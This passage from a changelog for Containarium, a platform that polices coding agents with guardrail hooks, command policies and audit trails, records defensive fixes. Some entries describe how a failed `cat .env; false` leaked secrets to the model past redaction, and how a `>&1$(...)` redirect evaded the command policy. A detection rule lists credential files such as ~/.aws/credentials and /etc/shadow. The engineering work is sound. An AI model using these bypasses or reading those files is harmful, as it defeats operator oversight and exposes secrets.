  every prompt refused. This includes every box that used the daemon's
  `builtin` engine unit. A box whose client is too old or whose hooks are not
  firing may instead be running unguarded; its coverage says which. The
  daemon keeps the hook drop-in in such boxes (fail closed, per
  #3951), stops and removes the retired
  `containarium-guardrail-reference-engine.service`, and reports the box
  `NOT_COVERED_ENGINE_NOT_CONFIGURED`, never `COVERED` (the client and hook
  checks run first, so a box whose client is below the minimum reports
  `NOT_COVERED_CLIENT_TOO_OLD`, and one whose long-running client has no hook
  stamp reports `NOT_COVERED_HOOKS_NOT_FIRING`, even when the client lookup
  found no client). Every reported box carries a
  new `engine_not_configured` field while no engine is configured, whatever
  its coverage. To recover, configure
  an engine with `--guardrail-hook-engine-unit` / `--guardrail-hook-engine`,
  or, as the break-glass, switch the hook off for a box with
  `containarium guardrail dropin disable <box>`. `guardrail dropin enable`
  with no engine configured installs the same deny-everything hooks and
  prints a warning. The `builtin` value is retired and read as "no engine",
  with a warning. Removal of the retired unit is retried with backoff (up to
  an hour, or the check interval if longer) if it fails, and never fails `guardrail dropin disable`.
  With no engine configured, the install's smoke test requires the hook's
  `PreToolUse` answer to be a deny decision, and the check repeats it once
  per box and daemon run: a hook binary pinned with
  `--guardrail-hook-binary` that predates this change allows instead, so it
  is refused, the box is left with no drop-in and reports
  `NOT_COVERED_NOT_INSTALLED` ("the hook binary did not deny with no engine
  configured ... refresh it"). A re-check run that cannot complete leaves
  the drop-in in place and reports `UNKNOWN` until a later check completes
  it, retried with backoff (one check interval, then doubling up to an
  hour or the interval if longer; after 3 attempts the detail says "could
  not verify for N checks"), and the retired unit is removed meanwhile. A
  box whose client is below the minimum reports
  `NOT_COVERED_CLIENT_TOO_OLD` before the re-check runs, so it can keep a
  drop-in naming an allowing binary until its client is upgraded. Refresh a
  pinned copy with this release.
- **Breaking: the built-in guardrail detection rules are removed.** The CLI,
  the hook and the gateway's inbound scan no longer detect anything
  themselves: the reference rules engine (regular expressions for email,
  phone, SSN, IPv4, card numbers, private keys, an access-key shape and the
  inbound unsafe-code and prompt-injection signatures) is gone, and nothing
  replaces it. One rule list remains: the gateway's no-policy baseline
  (`internal/guardrail/baseline.go`), whose removal is tracked in #3955. Name
  an engine that implements `GuardrailEngineService`. With none configured:
  `guardrail scan` and `guardrail apply` stop with "guardrails not
  configured" before reading or writing anything (`--engine` is now
  required); `guardrail hook` denies every `PreToolUse` call, refuses every
  prompt, and withholds tool results; the model gateway has no inbound
  engine, so an inbound BLOCK rule blocks every response with
  `engine_error`. **A daemon setting that names an external inbound engine
  for the gateway does not exist yet and must land before the release that
  carries this change.**
- `guardrail engine serve` refuses to start unless `--mock` is passed, and
  then serves a mock engine that flags only its documented
  `CONTAINARIUM-GUARDRAIL-MOCK-<KIND>` markers. The hook, `guardrail apply`
  and `guardrail verify` refuse the mock's engine id (`containarium-mock`),
  so mock output never produces a PASS attestation.
- The hook has no in-process pattern pass. A tool result the engine cannot
  scan is withheld: its strings are replaced by a notice, keeping the
  result's JSON shape (keys, numbers, booleans, and `type`/`mimeType`/`mode`
  values that are a lowercase word or MIME type of at most 20 bytes), or the
  whole result when nothing but such kept values would remain. Tool results and prompts go to the engine whatever
  their size. New hook record outcomes say what was not scanned and why:
  `NOT_SCANNED_WITHHELD` (replaced before the model saw it),
  `NOT_SCANNED_PARTLY_WITHHELD` (strings replaced; numbers, object keys or
  type tokens kept and delivered unscanned, with counts) and `NOT_SCANNED_DELIVERED` (reached the model as it
  was). `guardrail verify`
  is otherwise unchanged.

### Fixed

- **The macOS 11 client (`containarium-darwin-<arch>-macos11`) builds again on Go 1.27** (#3966). The release build's workaround for macOS 11 stopped working with the Go 1.27 toolchain, which would have failed the next release. It now sets the minimum macOS version through the linker's own flag, and changes only the one certificate-chain call macOS 11 lacks instead of replacing Go's Darwin verification code with Go 1.24's, so the `-macos11` client again rejects chains containing a distrusted key, as the regular clients do. The build checks that both binaries declare macOS 11.0 as their minimum. The binaries still cannot be run-tested on macOS 11 by the release.

## [0.146.0] - 2026-12-04

### Added

- **A run can allow every command nothing else decides, with each one recorded** (#3903). `command_policy.unlisted_action` takes a third value, `ALLOW_RECORDED`: a command that no allowlist entry, tool-access level or rule decides runs, and its `START` event (new audit class `UNLISTED_ALLOWED`) is stored before it runs. A command that cannot be recorded is refused and ends the run. Hard denies, deny entries, the effect guards and the level's own deny rules still refuse first, and a line that does not parse or cannot be resolved is still refused. It is refused with `INVALID_ARGUMENT` at run start on a box below tool access `build_tools`. A daemon advertises `box_run_unlisted_allow`; an older daemon rejects the unknown value, so check `SystemInfo.capabilities` first.

### Changed

- A cross-tenant connection that gets through now raises a CRITICAL `CROSS_TENANT_FLOW` finding for the **initiating** tenant only; the **targeted** tenant gets a separate MEDIUM, record-only `CROSS_TENANT_FLOW_INBOUND` finding (subject = the initiating tenant, evidence oriented as the connection ran). Before, both tenants got a CRITICAL finding and the targeted one read as if it had initiated. The initiator is the side whose veth saw the first packet earlier, paired within one poll; a record with no mirror still counts as an initiator. CRITICAL findings already open for targeted tenants stay open until resolved (#3909).

### Fixed

- A probe of a closed UDP port no longer gives the targeted tenant a CRITICAL cross-tenant-flow finding for its own ICMP port-unreachable replies: an ICMP record that answers another flow in the same poll is recognised from context and raises nothing of its own (#3929).
- **A policed run refuses an `agent-box` that would not record Read, Grep or Glob** (#3860). The staging check only confirmed that the box's `agent-box` answered `permission-hook` and `run-supervise`, so a build from before v0.141.0 passed it and then silently left every Read, Grep and Glob call out of the audit. The daemon now also requires either the `observes:` line that `permission-hook` prints, or an `agent-box` version of 0.141.0 or later (those builds observe the tools without printing the line); otherwise the run is refused with "agent-box on this box predates read-tool observation: update it".

### Security

- The `containarium-otel-sidecar` image now builds its collector with `config/configgrpc` and `config/confighttp` v1.71.0, fixing GHSA-vf52-ppm4-c35w (a pre-authentication memory exhaustion in the zstd decoder). The v0.145.0 sidecar image failed its Trivy gate on this and was not published.

## [0.145.0] - 2026-12-04


### Added

- `containarium doctor` now warns, in an advisory section that does not change the exit code, when the audit anchor exists only as a local file with no bucket or timestamp authority configured, so losing the host's disk loses the proof the audit chain was not rewritten.
- **A caller can choose that a command nothing else decides costs one call, not the whole run** (#3897). `StartBoxRunRequest.command_policy.unlisted_action` takes `END_RUN` (today's behaviour, the default) or `REFUSE_CONTINUE`: every command that is only not allowed or cannot be checked is refused for that one call with a fixed hint that names no argument, a `REFUSED_CONTINUED` event is recorded, and the run goes on. `command_policy.max_continued_refusals` (1 to 20, default 5) bounds how often; the next refusal is a `BLOCKED` carrying the new `continued_refusals` count. Hard denies and an audit failure still end the run. A daemon advertises `box_run_refuse_continue` when it honours both fields; an older one ignores them.
- Agent runs with a command policy can now carry `command_policy.deny` entries that win over the allowlist, and every policed run has effect guards that refuse a redirect outside the working directory, a privilege change and a credential path (new audit class `ORG_DENIED`/`GUARDED`, close reasons `ORG_DENY`/`GUARD`, capability `box_run_command_deny`). Commands that did these things under an allowing level are now refused.
- Sensitive-file-open telemetry (#3906, umbrella #3904): a third eBPF object, `openwatch`, hooks `security_file_open` and reports successful opens of a configured set of sensitive names from inside tenant containers. Loader and CI load test only; the CLI, proto and detection rule follow. Not embedded in the binary yet.
- New `StreamFileOpenEvents` API (`GET /v1/security/file-events`, admin + `security:read`): streams successful opens of sensitive file names (credential and key locations) in tenant containers, attributed to the container, with a bounded in-memory replay (#3913). Server side only; the `containarium security file-events` command and daemon wiring follow.
- Release binaries now bundle the file-open telemetry object (`openwatch.bpf.o`) alongside the network-policy and exec objects, so `CONTAINARIUM_NETWORK_POLICY_BPF_OBJECT=embedded` covers `security file-events` too; a custom build still loads it from the sibling of the netpolicy object path (#3914).
- A new MEDIUM, record-only detection rule, `sensitive-file-open`, raises a finding when a process in a box opens a well-known credential or key file (SSH keys, `authorized_keys`, `~/.aws/credentials`, `~/.docker/config.json`, `~/.kube/config`, a GPG secret keyring, `/etc/shadow`) and its task name is not on a built-in per-file allowlist. It needs the file-open telemetry, reports a repeat of the same open once per 5 minutes, and is matched by program name and file name, so it is detection of casual access, not a control. Findings carry the open as evidence (#3914).
- `containarium security file-events [--container] [--since] [--follow] [--json]` shows successful opens of sensitive file names (credential and key locations) in tenant containers, attributed to the container, and `sentry status` reports `file-open-telemetry`. The daemon starts the file-open watcher with the other telemetry; it needs the sibling `openwatch.bpf.o` object and kernel 5.11 or newer, and reports `unavailable (<reason>)` otherwise without affecting flow rules or exec telemetry (#3916).

### Changed

- **`audit verify-anchor` reports a recorded anchor epoch break** (#3772). A break made by `audit anchor new-epoch` is printed as a break (when, who, why, the archive and its sha256) instead of being invisible, and the run fails if the archive is missing, has changed, or does not end at the anchor the break records. A drop in the anchor with no break record still fails as before. The bucket and timestamp-token copies are not yet checked across a break.
- **A reset audit chain is reported at daemon startup** (#3772). When the audit database was recreated or restored and its chain is behind the anchor file's last checkpoint, the daemon now says so once, when it starts, instead of after the first anchoring interval. The message and `containarium doctor` point at `containarium audit anchor new-epoch` for a deliberate reset. Readiness and `/health` report the state from startup; the refused-publish counter is unchanged.
- **Anchor epochs are numbered, and the bucket and timestamp-token copies follow them** (#3772). After `audit anchor new-epoch`, an external copy used to refuse or collide because objects are keyed by checkpoint alone. Epoch 2 and later now publish under `<prefix>epoch-<n>/` in the bucket and `<anchor-path>.tsa/epoch-<n>/` for tokens (epoch 1 keeps its names, so nothing existing moves), and `audit verify-anchor` checks each earlier epoch against its verified archive: a bucket object or token the archive does not hold fails.
- **A headless run can ask which tools the box has without losing the run** (#3898). The base tool-access level now allows `which`, `type`, `go version`, `go help`, `go env` and a bare `go` (usage text only); `go env -w` and `-u` stay refused at every level, and no other `go` subcommand opens at the lowest level. Runs used to end on `which` and on a bare `go`.
- Documented, and pinned with tests, who gets a cross-tenant-flow finding: one connection that gets through can raise a CRITICAL finding for the initiating tenant and a second for the targeted tenant (its record reads as if it were the source, with 0 packets unless it answered); the sentry guide now says so (#3909).

### Security

- The managed-toolchain `buf` is now 1.76.0 (built with `golang.org/x/net` v0.63.0), so the reviewed exception for CVE-2026-78661 in `bin/buf` is removed and the toolchain scan no longer needs it (#3580).
- The managed-toolchain scan now carries reviewed, expiring exceptions for two more node-tar advisories in the pinned npm (CVE-2026-140230, CVE-2026-140231; memory exhaustion on a crafted archive, fixed only in tar 8.0.0), the same class as the existing entries and expiring 2027-01-01 (#3887).
- The daemon's signed self-measurement now includes the file-open (openwatch) eBPF object while its watcher has it loaded, the same as the exec object, so a swapped or modified `openwatch.bpf.o` changes the measurement (#3923).

### Documentation

- **Runbook: "The audit database was recreated or restored"** (#3772). Step by step recovery with `containarium audit anchor new-epoch`, what it writes, what `audit verify-anchor` shows afterwards, and what the recovery does not protect against. The "daemon refuses to anchor" section now describes startup detection.

## [0.144.2] - 2026-12-02


### Added

- **`containarium audit anchor new-epoch`** (#3772). Recovery for an audit anchor that refuses to publish after the audit database was recreated or restored. It archives the old anchor file with its sha256 (never deleting it), starts a new file whose first line is a break record naming who ran it and why, and records the same in the audit chain (`audit_anchor_new_epoch`). It must run as root and does nothing without `--reason` and `--confirm-new-epoch`. `audit verify-anchor` does not yet report the break as a break; that follows.

### Changed

- **The slides-agent image no longer resolves dependency version ranges from the registry at build time** (#3888). Its two security overrides (`react-router`, `cross-spawn`) are now a committed patch to the pinned upstream lockfile at exact versions, hash-checked before and after it is applied, and the image only ever installs with `--frozen-lockfile`.

## [0.144.1] - 2026-12-02


### Changed

- **The managed-toolchain vulnerability gate accepts npm's bundled `tar` advisories for a limited time** (#3882). v0.144.0 was tagged but its release did not publish: 17 `node-tar` advisories published after v0.143.1 failed the gate on the `tar` 7.5.22 that npm 12.2.1 bundles. Each is accepted per CVE, scoped to that one path, with the reasoning in the entry, until 2027-01-01. The release and toolchains workflows also print the scan's findings when the gate fails. v0.144.1 carries the v0.144.0 changes.

## [0.144.0] - 2026-12-02


### Added

- A headless agent run is no longer ended by the first shell `grep`, `cat`, `head`, `tail` or `find` that its tool-access level does not allow: that one call is refused with a hint to use the `Grep`, `Read` or `Glob` tool and the run continues, up to five times per run. The audit trail records it as the new `REFUSED_CONTINUED` event kind, distinct from the run-ending `BLOCKED`. Hard denies, unresolvable commands and an unavailable audit still end the run (#3873).

### Fixed

- `/health` no longer stays "degraded: postgres unavailable" after a degraded start once every Postgres-backed store family has been installed in-process: the core Postgres readiness entry now follows the recovery, so no daemon restart is needed (#3822).
- Fixed a data race where peer health and last-seen time were read without the peer pool lock while discovery updated them, which could show a stale health value or a torn last-seen timestamp on backend listings (#3837).

### Security

- Closed a bypass of the run command policy's redirect-target refusal: a redirect target immediately followed by a command substitution (for example `>&1$(...)`) is now refused instead of being read as a file descriptor or `/dev/null` (#3875).

## [0.143.1] - 2026-12-02


### Fixed

- **The slides-agent image builds again** (#3870). The v0.143.0 image failed its pre-publish vulnerability scan on two transitive dependencies of the bundled open-slide app (react-router and cross-spawn); the build now pins both past the fixed versions, so no v0.143.0 slides-agent image was published and v0.143.1 is the first release carrying it.

## [0.143.0] - 2026-12-01


### Changed

- Headless agent runs may use `grep`, `cat`, `head`, `tail` and `wc` at every tool-access level, and a level rule now refuses output redirection to anything but `/dev/null` or a file descriptor (`2>&1`), so an allowed command can no longer write to an arbitrary path (#3867).

## [0.142.2] - 2026-11-29


### Added

- **A backend can be cordoned: healthy and reachable, but out of unpinned placement rotation** (#3508). `POST` and `DELETE /sentinel/backends/cordon` (sentinel admin secret) set and clear a flag on the sentinel's backend record; `/sentinel/peers` carries it to signed daemons, and the pool pickers skip a cordoned peer, so an unpinned create can no longer land on a host that was handed back and is waiting for a wipe. `healthy` is unchanged by a cordon, a pinned create is still accepted, and the cordon survives a sentinel restart. Only tunnel backends can be cordoned. The cordon takes effect only when both the sentinel and the daemons run this release: an older daemon ignores the flag, and a daemon whose sentinel does not report cordons keeps the last cordon it learned instead of clearing it. `ListBackends` and the `backends` command do not show it yet.
- **A daemon option turns the failed-command wrapper on in the managed guardrail drop-in** (#3851, follow-up to #3840). `--guardrail-hook-wrap-failed-commands` (off by default) adds `--wrap-failed-commands` to the `PreToolUse` hook's `args` in every box's drop-in. Switching it either way changes the drop-in, so coverage reads boxes installed under the other setting as "from an earlier daemon configuration" and repairs them. The wrapper still applies only where Claude Code will run the wrapped command, and the drop-in grants no `Bash` allow: the agents must run under `bypassPermissions`, or a settings file the hook reads (managed, the box user's or the project's; only managed when it sets `allowManagedPermissionRulesOnly`) must allow all of `Bash`, and a settings file with a `Bash` ask rule, or one the hook cannot parse, stops the wrapper in every mode, even a file ignored under `allowManagedPermissionRulesOnly` (see `docs/architecture/guardrail.md`, "Managed hook drop-in").

### Changed

- **The guardrail hook no longer wraps `Bash` commands unless asked** (#3765, #3840). v0.142.0 turned the `EXIT`-trap wrapper on by default; it is now opt-in, so `containarium guardrail hook PreToolUse` leaves every `Bash` command as it is unless it is run with `--wrap-failed-commands` (or `=true`). The wrapper is unchanged where it is enabled: it still applies only in `bypassPermissions`, or in `default`, `acceptEdits` or `dontAsk` mode when the settings allow all of `Bash`, and a failed command's output reaches the model unredacted wherever it is not applied. To keep the v0.142.0 behavior, add the flag to the hook command in the Claude Code settings. A box that gets its hooks from the managed drop-in opts in with the daemon option `--guardrail-hook-wrap-failed-commands` (#3851).
- **The managed guardrail drop-in's install smoke test now runs the drop-in's own `PreToolUse` command line** (#3856, follow-up to #3851). Besides `guardrail hook --help`, the daemon runs the exact `args` it is about to write (including `--wrap-failed-commands` when `--guardrail-hook-wrap-failed-commands` is on) with a harmless synthetic event, as the box user. A pinned hook binary that rejects them (for example a copy older than v0.142.0, which does not know `--wrap-failed-commands`) is refused at install: the box reports not installed, with the binary's "unknown flag" text in the detail, instead of covered while every tool call is blocked. A pinned copy must be at least v0.142.0 for the wrapper option; with the option off an older copy still installs (see `docs/architecture/guardrail.md`, "Managed hook drop-in").

## [0.142.1] - 2026-11-29


### Fixed

- **Agent runs can reach the built-in Guardrails engine** (#3847). The built-in reference engine's socket is open only to the `guardrail` group, and only the box's login user was added to it, so the hook run by an agent as the run user (`ctn-run`) got `permission denied`, failed closed, and blocked every prompt in enforce mode. The engine install now also adds the run user to the group when it exists, and a run user created after the engine joins the group when it is provisioned, so membership is granted whichever comes first. The socket's mode is unchanged. The install and the periodic coverage check test the socket as the run user too, so a box installed by an earlier daemon reports the engine as not reachable and is repaired. A box with no run user is unchanged. Turning Guardrails off still leaves the group and its members in place.

## [0.142.0] - 2026-11-29


### Added

- **A caller can tell its own box run from one started by hand** (#3668). `StartBoxRunRequest.client_token` is an opaque identifier the caller chooses (at most 128 bytes of UTF-8, no control characters). It is stored on the run record and returned as `BoxRun.client_token` by `StartBoxRun`, `ListBoxRuns` and `StopBoxRun`, including after a daemon restart, so a caller that lost a start's response can find its run by the token instead of by name and start time. A run started without one, including every run started from the CLI or over SSH, shows an empty token. The daemon never interprets or deduplicates it. Advertised as the `box_run_client_token` capability.
- **`ListBackends` says why a backend is unhealthy** (#3722). `BackendInfo.unhealthy_reason` is a typed `BackendUnhealthyReason` set next to `healthy` and derived from the same inputs, so `healthy` is true exactly when it is `UNSPECIFIED`: `NO_RECENT_HEARTBEAT` (a peer that was healthy no longer passes the sentinel's health checks), `NEVER_SEEN` (a peer that has not been healthy since the daemon started tracking it) or `DRIVER_ERROR` (the local Incus liveness probe is failing). `containarium backends list`, `backends get` and `pool list` print the reason in the `HEALTH` column, and the MCP `list_backends` and `get_backend` tools name it. A daemon that predates the field leaves it `UNSPECIFIED` on an unhealthy backend, shown as a bare `✗`.

### Security

- **The coding-agent guardrail hook redacts a failed shell command's output where it can** (#3765). A failed `Bash` call reached the model as an error result, which Claude Code does not pass through `PostToolUse`, so `cat .env; false` sent the raw values to the model (observed live in `docs/verification/2026-W48-guardrail-hook.md`). `containarium guardrail hook PreToolUse` now prefixes a `Bash` command with an `EXIT` trap that prints `[exit status N]` for a non-zero status and exits 0, so the output is redacted like any other result, and the session context tells the model what that line means. It is applied only where Claude Code will run the wrapped command: in `bypassPermissions`, or in `default`, `acceptEdits` or `dontAsk` mode when the managed, user or project settings allow `Bash` or `Bash(*)` (only managed settings count under `allowManagedPermissionRulesOnly`), and no `Bash` ask rule is set. Outside `bypassPermissions`, under narrower rules (for example `Bash(git status *)`) or rules given only with `--allowedTools`, and in any mode with a `Bash` ask rule or in `plan` or `auto` mode, commands are left as they are and a failed command's output still reaches the model. On by default; `--wrap-failed-commands=false` turns it off. A command with its own `EXIT` trap, `exec`, a shell killed by a signal, a background command and `PowerShell` are not covered.

## [0.141.3] - 2026-11-28


### Fixed

- **The `slides-agent` image builds again: Chromium CVEs cleared** (#3829). The v0.141.2 sidecar build failed its blocking vulnerability gate on 108 HIGH Chromium CVEs, so that release's `slides-agent` image was never published. The runtime now builds on Debian 13 (`node:22.23.4-trixie-slim`), whose security archive already carries the fixed Chromium, and a `CHROMIUM_MIN_VERSION` build argument fails the build if the installed Chromium is older than that floor. v0.141.2 is superseded by this release.

## [0.141.2] - 2026-11-28


### Fixed

- **This release supersedes v0.141.1, which was tagged but never released** (#3825). Its release build stopped at the Caddy asset (the entry below), so v0.141.1 has no GitHub Release and no binaries; its daemon image, sidecar images and Python distro did publish. Everything listed under [0.141.1] ships here, most importantly **the guardrail hook can be switched on with a stock release install** (#3823): the released linux daemon is built static, and a daemon that still cannot pin its hook binary warns at start and answers `FAILED_PRECONDITION`.
- **The release build pins every Caddy DNS provider plugin** (#3825). `make build-caddy` pinned Caddy (`CADDY_VERSION`) and `caddy-l4`, but built the nine `caddy-dns/*` providers unpinned, so each resolved to its newest release. When `caddy-dns/azure` v0.7.0 started requiring Caddy v2.11.9, the v0.141.1 release build stopped at the Caddy asset and published no GitHub Release (its images and Python distro did publish). Each provider is now pinned to the version the v0.141.0 asset was built with, and `TestCaddyModulesInSyncWithMakefile` fails on an unpinned one.

## [0.141.1] - 2026-11-28


### Fixed

- **The guardrail hook can be switched on with a stock release install** (#3823). The released `containariumd-linux-amd64` was built with cgo on, so it was dynamically linked, and the daemon refuses to pin a dynamically linked executable into a box as the hook binary; with no `--guardrail-hook-binary` (and nothing in the bundle to point it at), every `SetGuardrailHook` enable failed. Every `containariumd` build in the `Makefile` now sets `CGO_ENABLED=0` (the `embed_bpf` tag is kept), and `scripts/test-release-artifacts.sh` asserts `CGO_ENABLED=0` for the daemon artifacts as it already did for the client. A daemon that still cannot pin its hook binary now logs a warning at start, and an enable answers `FAILED_PRECONDITION` with how to fix it instead of a generic internal error; the message names no host path.

## [0.141.0] - 2026-11-22


### Added

- **Run audit covers reads and searches** (#3802). With a command policy attached, an engine run's audit now also records the agent's `Read`, `Grep` and `Glob` calls: the file read or the search directory and pattern, in the same event feed as shell commands. These tools are observed, not decided, and their content is never recorded.
- **Exclusive box runs** (#3805). `StartBoxRunRequest.exclusive` starts a run that is the only run on its box while it is live. A start that conflicts is refused with a typed reason (`OTHER_RUN_LIVE` or `EXCLUSIVE_RUN_LIVE`) in the error's details. Advertised as the `box_run_exclusive` capability.

### Fixed

- **The Caddy release asset builds with fixed `go-jose`, `klauspost/compress` and `grpc`** (#3807). The v0.140.0 release build stopped at its scan of the Caddy asset (#3579), which found five HIGH findings in modules Caddy's own `go.mod` resolves too old, so v0.140.0 has no GitHub Release; its daemon image, sidecar images and PyPI package did publish. `make build-caddy` now replaces `go-jose/v4` with v4.1.6, `klauspost/compress` with v1.18.7 and `grpc` with v1.83.2. Use v0.141.0 rather than v0.140.0: it carries the same changes plus a Release (a v0.140.1 was prepared but never tagged).

## [0.140.0] - 2026-11-22


### Changed

- **The run user is prepared when a tool-access level is recorded** (#3798). Recording a level on a running box (`SetContainerToolAccess`) now creates `ctn-run`, applies its sudo grant and run directory, and stages the agent CLI into its home right away, as the first platform run would. The box is then "up, not signed in" and the run-user sign-in terminal has a CLI to run, instead of the first run creating the user and being refused. Idempotent and best effort: a failure or a slow box is logged and the first run retries it, and the RPC waits at most 30 seconds. Clearing a level never removes the user. A recipe deploy is unchanged.
- **A headless run may run `git merge-base` (#3790).** A platform-started run could not compute where a branch forked from its base, so a run that compares a pull request's head with its base could not make that comparison. `git merge-base` (and its `-C <dir>` and `--git-dir=` forms) is now allowed at every tool-access level; it only reads history. No other git subcommand is added.

### Added

- **Read a structured run's stderr through the daemon API (#3757).** A run started with `structured_output` keeps its engine's stderr in a separate file, which no RPC served, so a run that failed before writing its result object (an expired sign-in, a network error, a crash) left an empty log and no way to see why. `TailBoxRunLog` now takes `stream: BOX_RUN_LOG_STREAM_STDERR` to read that file with the same offset, window, follow and `ended` rules, and the response names the log it read. `containarium code logs --stderr` and the MCP `code_logs` tool's `stream: "stderr"` use it. A run without a stderr log (any plain-text run) is `FAILED_PRECONDITION`; plain reads are unchanged. Advertised as `box_run_stderr` in `SystemInfo.capabilities`; against an older daemon, which would ignore the field and serve the run's log, the CLI and the MCP tool refuse the window instead of showing it as stderr.
- **`BUILD_TOOLS` runs can install a Python repository's dependencies** (#3788).
  `agent-python setup`, `agent-python test` and `agent-python venv` (each with an
  optional directory) are now allowed at `BUILD_TOOLS` and `FULL_SUDO`; the
  helper's `-- CMD` passthrough form is denied by rule at every level (including
  quoted or tab-separated spellings of `--`), and plain
  `pip` / `python3 -m pip` stay refused. Nothing changes at `NONE`. The helper
  is present on agent-runtime boxes deployed with `toolchains=python`.

### Security

- **`containarium label list` escapes control characters in label keys and values** (#3343). A label set on a box could carry an escape sequence or a line break that cleared the terminal or forged a row in the table; such characters now print as visible escapes (`\x1b`, `\r\n`). Clean labels print unchanged. The CI check for unescaped tenant values now also covers label maps and `%-*s`-padded table columns.
- **Tenant attribution uses only host-known box addresses** (#3774, follow-up to #3690). A box's own report of its IP no longer names it in the network-policy tenant map or in the source-IP map the telemetry collector uses. A box whose address the host does not know is unattributed until the host learns it, instead of being attributed to whatever address it claims. Core services keep their isolation tag when the host has no address for them. Without the eBPF network-policy enforcer, the source-IP map is now written empty, since its only address source is the host.

## [0.139.0] - 2026-11-18


### Added

- **`containarium guardrail hook <event>` redacts what a coding agent gives the model, inside the box** (#3761). It is a Claude Code hook handler: it replaces a tool result with a copy in which secrets and personal data are `[[TYPE:…]]` markers, restores personal-data markers in file paths and in the new content of `Edit` / `Write` / `NotebookEdit`, denies an edit that uses a secret marker or an unknown one, denies `WebFetch`, blocks a prompt that contains a finding, and denies every tool call while the detection engine is not ready. Detection is a `GuardrailEngineService` on a local socket (`--engine`), or the in-tree reference rules engine by default; nothing leaves the machine and no credential is read. The marker key, the marker map and a bounded findings spool are kept 0600 under `$XDG_STATE_HOME/containarium-guardrail`. This release adds the handler only: nothing installs the hooks yet (#3762), so nothing changes until you configure them. The reference engine's private-key rule now flags a key through its `END` line, not only the header, which also applies to `guardrail scan` and `guardrail apply`. See "Coding-agent hooks" in `docs/architecture/guardrail.md` for what the hooks do not cover.
- **Guardrail hook as a managed drop-in, with a per-box coverage check** (#3762).
  `containarium guardrail dropin enable <box>` makes the daemon install a
  pinned hook binary and a root-owned Claude Code managed-settings drop-in
  into the box, which the box user's own settings cannot switch off;
  `disable` removes both and is the break-glass for a broken hook, because
  the hooks block on failure. `guardrail dropin coverage [box]` shows the
  result of a periodic check (every 5 minutes by default): `COVERED`, or
  why not (not installed, tampered, client too old, engine not running,
  hooks not firing). Coverage is tamper-evident, not tamper-proof. New
  daemon flags: `--guardrail-hook-check-interval`,
  `--guardrail-hook-min-client-version`, `--guardrail-hook-timeout`,
  `--guardrail-hook-engine-unit`, `--guardrail-hook-engine`,
  `--guardrail-hook-binary`, `--guardrail-hook-exec-timeout`. The hook
  binary must be statically linked; the daemon runs it once in the box
  before it writes the drop-in. The hooks run
  `containarium guardrail hook <event>` (#3761).
- **The daemon installs a guardrail engine service with the managed hook drop-in** (#3767).
  `containarium guardrail dropin enable <box>` now also installs and starts
  the in-tree reference engine in the box as
  `containarium-guardrail-reference-engine.service`, run from the pinned
  binary as a non-root system user on
  `/run/containarium-guardrail-reference/engine.sock` (mode 0660, group
  `guardrail`), and adds the box user to that group. The drop-in is written
  only once that socket opens for the box user, so a box with no engine
  ends `COVERED` instead of blocked; `disable` stops and removes the unit
  (the group and the membership are left). New subcommand, in the client
  and the server binary: `containarium guardrail engine serve --listen
  unix://<path>`. **Changed defaults:** `--guardrail-hook-engine-unit` now
  defaults to `builtin` (was `containarium-engine.service`) and
  `--guardrail-hook-engine` to empty, meaning the built-in engine's socket.
  If you run your own engine in boxes, set
  `--guardrail-hook-engine-unit=<your unit>`: the daemon then installs
  none, and `--guardrail-hook-engine` defaults to
  `unix:///run/containarium-engine/engine.sock` as before. The daemon never
  writes a unit named `containarium-engine.service`. A `claude` session
  that was already running when the box user was added to the group must be
  restarted. The reference engine is regular expressions for proving the
  flow, not a detector to rely on; see "Built-in engine service" in
  `docs/architecture/guardrail.md`.

### Security

- **The sentinel can reach backends over verified TLS** (#3515). `/certs` (which returns private keys), `/authorized-keys`, SSH authorization and the SSH session shipper ran over plain http between the sentinel and a backend. A daemon with peer PKI now serves its peer certificate on the gateway port, and `containarium sentinel --backend-tls` verifies each of these calls against the pool's peer CA. Plain http stays the default in this release but logs a warning on every call; a later release makes TLS the default, after which plaintext needs `--backend-insecure-http`. Upgrade the daemons before setting `--backend-tls` on the sentinel.
- **Traffic metrics and the `cloud_container_id` label can no longer be steered by a tenant** (#3690). The traffic cache attributed flows by the address a box reports about itself, so a box could claim another box's address and have that box's traffic counted as its own. The cache now attributes a box only when its reported address is the one the host assigned (device config or a DHCP lease that agrees); a box whose address the host did not assign gets no traffic attribution, which is a failure for that box only. Separately, `cloud_container_id`, the identity telemetry is attributed by, is now an admin-only label at create time and on the label API, like `cloud_org_id`.
- **An operator can hold a box stopped** (#3721). `containarium stop --hold <box>` (`StopContainer` with `hold: true`) stops a box and keeps it stopped: the daemon turns `boot.autostart` off for it, refuses wake-on-HTTP for its routes with `503` and logs the refusal, and fails `ProvisionSkillBox`, `RunAgentSkill` and `RunCrew` with `FailedPrecondition` instead of starting it. The hold is stored on the instance, so it survives a daemon, Incus or host restart, and `GetContainer` / `ListContainers` report it as `held`. Only an explicit start by an operator-level caller (admin role: `containarium wake <box>`, `StartContainer`) lifts it and restores autostart and wake, and the release is logged; a tenant-level token starting a held box is refused with `PermissionDenied`. Before this, a box stopped on purpose was started again by a host restart or by any request to one of its routes. LXC runtime only; on the Kubernetes runtime `hold` returns `Unimplemented`.
- **Cluster machine certificates must name the current cluster's id** (#3689, stage 3b). A cluster autoscaler credential issued by name only is refused, so the autoscaler must be re-issued its credential. This follows the re-issue that every ready cluster received earlier. Re-issue the credential for any cluster reporting the refusal.

## [0.138.1] - 2026-11-16


### Added

- **Recipes can declare a live context directory for the box's agents** (#3726, first slice). A recipe with a `context: {files: [...]}` block gets `~<box_user>/.containarium/context/<recipe-id>/` inside the box at deploy, owned by the box user and mode 0755, with `CONTAINARIUM_CONTEXT_DIR` exported to post_start and to later login shells. The app writes its files there; any agent on the box can read them. A recipe that declares nothing is unchanged. The directory lives inside the box, so it covers a recipe whose app and agent share a container (such as `slides-agent`); sharing across separate containers, and the MCP read tool, are not in this slice.
- **The SDLC skills installer can take a signed skills release** (#3729). With
  `SDLC_SKILLS_BASE_URL` set, `scripts/install-sdlc-skills.sh` verifies a
  detached signature over the release's manifest with `openssl`, then the
  bundle's digest against the signed manifest, and installs nothing if either
  fails. It records the skills version it installed and keeps a box on it
  until `SDLC_SKILLS_VERSION` asks for another one. Off by default: without
  the base URL the installer takes the release asset as before, and no signing
  key is built in yet (`SDLC_SKILLS_TRUSTED_KEYS_FILE` supplies your own). See
  `docs/design/sdlc-skills-option-b.md`.
- **A box moves to another skills release only when asked, per box**
  (#3730). `containarium code skill-sets <box> --skill-sets <ids>
  --skills-version <version|latest>` moves one box to a signed skills release
